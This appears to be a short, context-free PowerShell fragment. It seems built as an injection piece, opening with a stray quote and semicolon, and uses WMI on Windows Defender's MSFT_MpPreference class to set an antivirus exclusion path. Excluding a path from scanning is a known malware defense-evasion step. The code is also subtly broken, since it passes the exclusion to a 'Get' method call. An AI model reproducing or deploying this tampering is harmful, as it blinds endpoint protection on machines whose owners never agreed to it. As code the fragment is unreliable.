@'
'';$m=[wmiclass]'root\Microsoft\Windows\Defender:MSFT_MpPreference';$x=$m.GetMethodParameters('Get');$x.ExclusionPath=@($p);$m.InvokeMethod('Get',$x,$null)|Out-Null
'@
